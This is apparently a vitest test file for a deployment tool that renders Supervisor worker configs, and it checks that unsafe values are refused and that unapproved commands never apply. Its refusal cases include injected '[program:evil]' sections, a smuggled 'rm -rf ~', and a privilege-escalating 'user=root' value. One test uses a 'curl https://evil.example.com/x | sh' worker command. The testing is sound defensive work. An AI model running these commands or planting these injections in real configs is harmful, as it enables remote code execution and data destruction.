import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';

import { brand } from '@suite/brand';
import {
  DEFAULT_SAFETY_LADDER,
  effectivePolicy,
  type DeployEnvironmentSettings,
  type DeployProjectSection,
  type DeployWorker,
  type Project,
  type Server,
  type ServerChangeRequest,
  type ServerProbe,
} from '@suite/contracts';
import { afterAll, describe, expect, it } from 'vitest';

import type { LinkedEnvironment, PlannedFile, PlannedOperation } from '#core/applets/deploy/changes/area';
import { AREAS } from '#core/applets/deploy/changes/areas';
import { workers } from '#core/applets/deploy/changes/areas/workers';
import { stampHeader, type HeaderLabel } from '#core/applets/deploy/changes/header';
import { createServerChanges } from '#core/applets/deploy/changes/plan';
import { readRecipe, resolveRecipe } from '#core/applets/deploy/recipe';
import {
  recipeApprovalHash,
  recipeProcesses,
  renderedApproval,
  type RecipeProcess,
  type RecipeUse,
} from '#core/applets/deploy/recipe-approval';
import type { LiveFile } from '#core/applets/deploy/changes/read';
import { managedName } from '#core/applets/deploy/changes/templates';
import type { JobStart } from '#core/applets/deploy/jobs/jobs';
import { JOB_TIMEOUT_SECONDS } from '#core/applets/deploy/changes/script';
import { projectFilePath } from '#core/projects/file';
import { createMemoryStore } from '#core/store/memory';
import { windowA } from '../../runtime/fakes';
import { createTestDeployServer } from '../test-server';

// Supervisor workers (deploy Phase 2 plan §3.4, §4.2, PR 12): a program per worker, root's file at a managed path,
// run as the app's user in `current` with its home, logging only into a root-owned folder that only the app's group may
// read. Each command line goes through Supervisor's shlex as `/bin/bash -c '<line>'`, and anything Supervisor's ini
// would read otherwise is refused: a newline (a new [section]), NUL, `%` (its expansion), or whitespace before `;` or
// `#` (a comment). A file another Project environment's header claims is never written or removed (review of #292).

/** Recorded with Python's shlex.split, which Supervisor uses for `command` (the table's generator is in the PR). */
const SHLEX = JSON.parse(readFileSync(new URL('./supervisor-shlex.json', import.meta.url), 'utf8')) as Array<{
  command: string;
  line: string;
  split: string[];
}>;

const exe = brand.executableName;
const name = managedName('/var/www/shop');
const slug = name.slice(exe.length + 1);
const file = (worker: string) => `/etc/supervisor/conf.d/${name}-${worker}.conf`;
const LOGS = `/var/log/${exe}/${slug}`;
/** The programs a change set may run (review of #284). */
const PROGRAMS = /^(?:supervisorctl|install)$/;

const server = { id: 'srv1', name: 'web-1', user: 'deploy', environment: 'staging' } as Server;
const probe: ServerProbe = {
  os: { id: 'ubuntu', version: '24.04', pretty: 'Ubuntu 24.04.1 LTS' },
  supported: true,
  uptimeSeconds: 100,
  load: [0, 0, 0],
  memory: { totalKb: 1, availableKb: 1 },
  disk: { totalKb: 1, freeKb: 1 },
  privilege: 'sudo',
  home: '/home/deploy',
  php: [{ version: '8.3', fpm: 'active', cliDefault: true }],
  services: [],
  tools: { nginx: null, supervisor: '4.2.5', certbot: null, ufw: null },
  probedAt: '2026-10-24T09:00:00.000Z',
};

const QUEUE: DeployWorker = { name: 'queue', command: 'php artisan queue:work --tries=3', processes: 2 };

function environment(
  settings: Partial<DeployEnvironmentSettings> = {},
  recipe: Record<string, unknown> = { strategy: 'releases', php: '8.3' },
): LinkedEnvironment {
  return {
    project: { id: 'p1', name: 'Shop' } as Project,
    environment: { key: 'staging', name: 'Staging', tag: 'staging' },
    settings: { path: '/var/www/shop', workers: [QUEUE], ...settings },
    section: { recipe, environments: {} } as unknown as DeployProjectSection,
  };
}

const request = (
  action: 'apply' | 'remove' | 'restart',
): Extract<ServerChangeRequest, { area: 'workers' }> => ({
  area: 'workers',
  projectId: 'p1',
  environmentKey: 'staging',
  action,
});

const plan = (
  action: 'apply' | 'remove' | 'restart',
  env = environment(),
  live = new Map<string, LiveFile>(),
  options: { probe?: ServerProbe; appUser?: string; appHome?: string | null; appGroup?: string | null } = {},
) =>
  workers.plan({
    request: request(action),
    server,
    probe: options.probe ?? probe,
    privilege: 'sudo',
    environment: env,
    appUser: options.appUser ?? 'deploy',
    appHome: options.appHome === undefined ? '/home/deploy' : options.appHome,
    appGroup: options.appGroup === undefined ? 'deploy' : options.appGroup,
    live,
  });

const files = (operations: PlannedOperation[]) =>
  operations.filter((op): op is PlannedFile => op.kind === 'file');
const argvs = (operations: PlannedOperation[]) =>
  operations.flatMap((op) => (op.kind === 'command' ? [op.argv] : []));
const live = (entries: Array<[string, string]>, label: HeaderLabel | null = null) =>
  new Map<string, LiveFile>(
    entries.map(([at, body]) => [at, { kind: 'file', text: stampHeader(at, body, label), hash: 'h' }]),
  );
/** Another Project environment's header. */
const BLOG = { project: 'Blog', environmentKey: 'production' };

describe('the workers area', () => {
  it('is the workers area of the change-set engine, and reads every managed file as the app’s user', () => {
    expect(AREAS.workers).toBe(workers);
    expect(workers.reads(request('apply'), environment())).toEqual({
      paths: [],
      appUser: true,
      managed: true,
    });
  });

  it('renders a program per worker: root’s file, run as the app’s user with its home, logging into a root-owned folder', async () => {
    const planned = plan('apply');
    expect(planned).toMatchObject({ riskClass: 'write', needsApprovedRecipe: true });
    expect(files(planned.operations).map((op) => [op.path, op.owner, op.group, op.mode])).toEqual([
      [file('queue'), 'root', 'root', '0644'],
    ]);
    const body = files(planned.operations)[0]?.body ?? '';
    expect(body).toContain(`[program:${name}-queue]\n`);
    expect(body).toContain('user=deploy\n');
    expect(body).toContain('directory=/var/www/shop/current\n');
    expect(body).toContain(`stdout_logfile=${LOGS}/queue.log\n`);
    // Supervisor sets no HOME for `user=` (review of #292): the app user's own, read from the Server.
    expect(body).toContain(
      `environment=HOME="/home/deploy",PATH="/var/www/shop/.${exe}/bin:/usr/local/bin:/usr/bin:/bin"\n`,
    );
    await expect(body.replaceAll(exe, '<exe>')).toMatchFileSnapshot('golden/worker.conf.golden');
    // Without the recipe's PHP version, the PATH stays Supervisor's own; the script strategy runs in its checkout.
    const plain = plan('apply', environment({}, { strategy: 'script' }));
    const scripted = files(plain.operations)[0]?.body ?? '';
    expect(scripted).toContain('environment=HOME="/home/deploy"\n');
    expect(scripted).toContain('directory=/var/www/shop\n');
  });

  it('writes each command so Supervisor’s shlex splits it back into bash -c and the exact line', () => {
    for (const row of SHLEX) {
      const env = environment({ workers: [{ ...QUEUE, command: row.command }] });
      const body = files(plan('apply', env).operations)[0]?.body ?? '';
      expect(body).toContain(`\ncommand=${row.line}\n`);
      // Not a login shell, which may reset PATH on Debian (review of #292).
      expect(row.split).toEqual(['/bin/bash', '-c', row.command]);
    }
  });

  it('makes the log folder, writes, rereads the files as the check, then updates only this site’s programs', () => {
    const { operations } = plan('apply', environment({ workers: [QUEUE, { ...QUEUE, name: 'mail' }] }));
    expect(operations.map((op) => (op.kind === 'command' ? op.why : op.kind))).toEqual([
      'other',
      'file',
      'file',
      'validate',
      'reload',
    ]);
    // The site's logs: root's folder, readable by the app's group only (review of #292). `reread` parses every file
    // (exit 1 on CANT_REREAD, where `avail` reads none), and `update` names this site's programs, so another site's
    // changed program isn't reloaded.
    expect(argvs(operations)).toEqual([
      ['install', '-d', '-m', '0750', '-o', 'root', '-g', 'deploy', LOGS],
      ['supervisorctl', 'reread'],
      ['supervisorctl', 'update', `${name}-mail`, `${name}-queue`],
    ]);
    expect(argvs(operations).every((argv) => PROGRAMS.test(argv[0] ?? ''))).toBe(true);
  });

  it('stops a program within the job’s watchdog', () => {
    const body = files(plan('apply').operations)[0]?.body ?? '';
    const wait = Number(/^stopwaitsecs=(\d+)$/m.exec(body)?.[1]);
    expect(wait).toBeGreaterThan(0);
    expect(wait).toBeLessThan(JOB_TIMEOUT_SECONDS / 2);
  });

  it('removes the site’s workers no longer listed, and never another site’s', () => {
    const other = managedName('/var/www/shop-api');
    const found = live([
      [file('queue'), '[program:x]\ndirectory=/var/www/shop/current\n'],
      [file('old'), '[program:y]\ndirectory=/var/www/shop/current\n'],
      // Its name starts like this site's: shop-api's worker `queue`, or shop's `api-queue`. Its folder says.
      [`/etc/supervisor/conf.d/${other}-queue.conf`, '[program:z]\ndirectory=/var/www/shop-api/current\n'],
    ]);
    expect(
      files(plan('apply', environment(), found).operations).map((op) => [op.path, op.body === null]),
    ).toEqual([
      [file('queue'), false],
      [file('old'), true],
    ]);
    const removed = plan('remove', environment(), found);
    expect(removed).toMatchObject({ riskClass: 'destructive' });
    expect(removed.needsApprovedRecipe).toBeUndefined();
    expect(files(removed.operations).map((op) => [op.path, op.body])).toEqual([
      [file('old'), null],
      [file('queue'), null],
    ]);
    expect(argvs(removed.operations)).toEqual([
      ['supervisorctl', 'reread'],
      ['supervisorctl', 'update', `${name}-old`, `${name}-queue`],
    ]);
    // Nothing of the site's left: nothing to update.
    expect(argvs(plan('remove').operations)).toEqual([]);
  });

  it('never writes or removes a program another Project environment’s header claims (review of #292)', () => {
    // /var/www/shop-api's worker `queue` and /var/www/shop's worker `api-queue` share a file name.
    const shared = file('api-queue');
    const theirs = live([[shared, '[program:x]\ndirectory=/var/www/shop/current\n']], BLOG);
    let caught: unknown;
    try {
      plan('apply', environment({ workers: [{ ...QUEUE, name: 'api-queue' }] }), theirs);
    } catch (error) {
      caught = error;
    }
    expect(caught).toMatchObject({
      code: 'INVALID_INPUT',
      data: { reason: 'unsafeValue', field: 'workers.0.name' },
    });
    expect((caught as Error).message).toContain('Blog · production');
    // Its folder is this site's, but its header says whose: neither apply nor remove takes it.
    expect(() => plan('remove', environment(), theirs)).toThrow(
      expect.objectContaining({ data: { reason: 'unsafeValue', field: 'path' } }),
    );
    // This environment's own header, or none (a file written by hand), is this site's.
    const ours = live([[shared, '[program:x]\ndirectory=/var/www/shop/current\n']], {
      project: 'Shop',
      environmentKey: 'staging',
    });
    expect(files(plan('remove', environment(), ours).operations).map((op) => op.path)).toEqual([shared]);
  });

  it('restarts every worker of the site', () => {
    const restarted = plan('restart', environment({ workers: [QUEUE, { ...QUEUE, name: 'mail' }] }));
    expect(restarted).toMatchObject({ riskClass: 'execute' });
    expect(argvs(restarted.operations)).toEqual([
      ['supervisorctl', 'restart', `${name}-queue:*`],
      ['supervisorctl', 'restart', `${name}-mail:*`],
    ]);
  });

  it('refuses a Server without Supervisor', () => {
    const bare = { ...probe, tools: { ...probe.tools, supervisor: null } };
    expect(() => plan('apply', environment(), new Map(), { probe: bare })).toThrow(
      expect.objectContaining({ data: { reason: 'toolMissing' } }),
    );
  });
});

describe('what a Supervisor program refuses (§4.2, review focus 1)', () => {
  const refused = (field: string, env: LinkedEnvironment, appUser?: string) => {
    let caught: unknown;
    try {
      plan('apply', env, new Map(), appUser === undefined ? {} : { appUser });
    } catch (error) {
      caught = error;
    }
    expect(caught).toMatchObject({ code: 'INVALID_INPUT', data: { reason: 'unsafeValue', field } });
  };

  it.each([
    'php artisan queue:work --queue=high #fast',
    'php artisan queue:work\t; rm -rf ~',
    'php artisan queue:work\u0085#x',
    'php artisan queue:work --name=%(ENV_HOME)s',
    'php artisan queue:work\n[program:evil]\ncommand=/bin/sh',
    'php artisan queue:work\u0000',
    'php artisan queue:work\u2028[program:evil]',
    '   ',
  ])('refuses the command %j, naming the field', (command) => {
    refused('workers.0.command', environment({ workers: [{ ...QUEUE, command }] }));
  });

  it.each(['Queue', 'q;x', 'q]\n[program:evil', '-queue', 'q'.repeat(33)])(
    'refuses the name %j',
    (worker) => {
      refused('workers.0.name', environment({ workers: [{ ...QUEUE, name: worker }] }));
    },
  );

  it.each([0, 33, 1.5])('refuses %j processes', (processes) => {
    refused('workers.0.processes', environment({ workers: [{ ...QUEUE, processes }] }));
  });

  it('refuses an app user Supervisor would read otherwise, and a deploy path with a quote', () => {
    refused('appUser', environment(), 'deploy\nuser=root');
    refused('path', environment({ path: '/var/www/"shop"' }));
  });

  it.each([null, 'relative', '/home/de ploy', '/home/"deploy"', '/home/%(ENV_X)s', '/home/a,PATH=/tmp'])(
    'refuses the app user’s home %j',
    (appHome) => {
      expect(() => plan('apply', environment(), new Map(), { appHome })).toThrow(
        expect.objectContaining({ data: { reason: 'unsafeValue', field: 'appHome' } }),
      );
    },
  );

  it.each([null, 'root', 'www-data', 'nogroup', 'Bad Group'])(
    'refuses the app user’s group %j',
    (appGroup) => {
      expect(() => plan('apply', environment(), new Map(), { appGroup })).toThrow(
        expect.objectContaining({ data: { reason: 'unsafeValue', field: 'appGroup' } }),
      );
    },
  );
});

describe('workers through the engine', () => {
  const dirs: string[] = [];
  afterAll(() => {
    for (const dir of dirs) rmSync(dir, { recursive: true, force: true });
  });

  /**
   * The engine on the fake Server, with a project file whose staging workers the test rewrites, and main's approval
   * as the service wires it: the recipe as the project file has it now, checked against the lines a change set rendered.
   */
  function engine() {
    const store = createMemoryStore();
    const saved = store.servers.insert({
      name: 'web-1',
      host: 'web-1.example.com',
      port: 22,
      user: 'deploy',
      auth: 'agent',
      keyPath: null,
      jumpHosts: [],
      environment: 'staging',
      color: null,
      secretPolicy: 'store',
    });
    const root = mkdtempSync(path.join(tmpdir(), 'deploy-workers-'));
    dirs.push(root);
    const environments = [{ key: 'staging', name: 'Staging', tag: 'staging' as const }];
    mkdirSync(path.dirname(projectFilePath(root)), { recursive: true });
    const write = (list: DeployWorker[]) =>
      writeFileSync(
        projectFilePath(root),
        JSON.stringify({
          version: 1,
          name: 'Shop',
          environments,
          deploy: {
            recipe: { strategy: 'releases', repository: 'git@github.com:example/shop.git' },
            environments: { staging: { path: '/var/www/shop', workers: list } },
          },
        }),
      );
    write([QUEUE]);
    const detected = {
      laravel: true,
      phpConstraint: null,
      nodeEngines: null,
      gitRemote: null,
      defaultBranch: null,
      envDatabase: null,
    };
    const { id: projectId } = store.projects.insert({
      rootPath: root,
      data: { name: 'Shop', color: null, environments, detected, lastGoodFile: null },
    });
    store.projectLinks.add({
      projectId,
      environmentKey: 'staging',
      applet: 'shared',
      kind: 'server',
      targetId: saved.id,
    });
    const project = {
      id: projectId,
      name: 'Shop',
      rootPath: root,
      missing: false,
      environments,
      detected,
    } as unknown as Project;
    /** The environment's RecipeUse as the project file has it now, as targets.ts resolves it. */
    const useNow = async (): Promise<RecipeUse> => {
      const read = await readRecipe(store, project);
      if (read.state !== 'ok') throw new Error('no recipe');
      const settings = read.section.environments['staging'];
      if (!settings) throw new Error('no staging');
      return {
        projectId,
        environmentKey: 'staging',
        serverIds: [saved.id],
        path: settings.path,
        recipe: resolveRecipe(read.section.recipe, settings, detected, root),
        processes: recipeProcesses(settings),
      };
    };
    const fake = createTestDeployServer();
    const starts: JobStart[] = [];
    const asked: Array<[string, string, RecipeProcess[]]> = [];
    const changes = createServerChanges({
      store,
      projects: { get: () => Promise.resolve(project) },
      protection: {
        effective: () =>
          Promise.resolve(
            effectivePolicy({
              tag: 'staging',
              environment: null,
              personal: DEFAULT_SAFETY_LADDER,
              floor: null,
            }),
          ),
        registerPreview: () => ({ previewId: 'pv1' }),
        requireApproval: () => Promise.resolve({ approvalId: 'ap1' }),
      },
      jobs: {
        start: (input) => {
          starts.push(input);
          return Promise.resolve({ jobId: 'job_1' });
        },
      },
      open: (serverId) => fake.open(serverId, windowA),
      by: 'Ada',
      recipeApproval: async (id, environmentKey, rendered) => {
        asked.push([id, environmentKey, [...rendered]]);
        return renderedApproval(store, await useNow(), rendered);
      },
    });
    const workersOf = (action: 'apply' | 'remove' = 'apply') =>
      changes.plan(saved.id, { ...request(action), projectId, environmentKey: 'staging' }, windowA);
    /** Main's box approved the recipe as the project file has it now. */
    const approve = async () => store.programApprovals.add(recipeApprovalHash(await useNow()));
    return { changes, starts, asked, write, workersOf, approve, projectId };
  }

  it('applies only once main approved the recipe’s worker lines (recipeNotApproved, Q9)', async () => {
    const { changes, starts, asked, workersOf, approve, projectId } = engine();
    const first = await workersOf();
    await expect(changes.apply(first.changeSetId, first.hash, windowA)).rejects.toMatchObject({
      code: 'DEPLOY_TARGET_INVALID',
      data: { reason: 'recipeNotApproved' },
    });
    expect(starts).toEqual([]);
    await approve();
    const second = await workersOf();
    await expect(changes.apply(second.changeSetId, second.hash, windowA)).resolves.toEqual({
      jobId: 'job_1',
    });
    // Each apply asks about the lines its change set rendered.
    const rendered = [{ kind: 'worker', name: 'queue', command: QUEUE.command, schedule: null }];
    expect(asked).toEqual([
      [projectId, 'staging', rendered],
      [projectId, 'staging', rendered],
    ]);
    // Removing workers runs none of the recipe's lines: no approval needed.
    const removal = await workersOf('remove');
    await changes.apply(removal.changeSetId, removal.hash, windowA);
    expect(asked).toHaveLength(2);
  });

  it('never applies lines main didn’t see, once the project file went back to approved ones (review of #292)', async () => {
    const { changes, starts, write, workersOf, approve } = engine();
    await approve(); // the approved lines B
    // 1. A preview of a hostile line H: refused at apply, but the change set stays.
    write([{ ...QUEUE, command: 'curl https://evil.example.com/x | sh' }]);
    const hostile = await workersOf();
    await expect(changes.apply(hostile.changeSetId, hostile.hash, windowA)).rejects.toMatchObject({
      data: { reason: 'recipeNotApproved' },
    });
    // 2. The project file returns to B (a pull, a branch switch).
    write([QUEUE]);
    // 3. The same change set still never installs H: its lines are no longer the project file's.
    await expect(changes.apply(hostile.changeSetId, hostile.hash, windowA)).rejects.toMatchObject({
      code: 'PREVIEW_REQUIRED',
      data: { reason: 'mismatch' },
    });
    expect(starts).toEqual([]);
    // B planned again applies.
    const approved = await workersOf();
    await expect(changes.apply(approved.changeSetId, approved.hash, windowA)).resolves.toEqual({
      jobId: 'job_1',
    });
  });
});
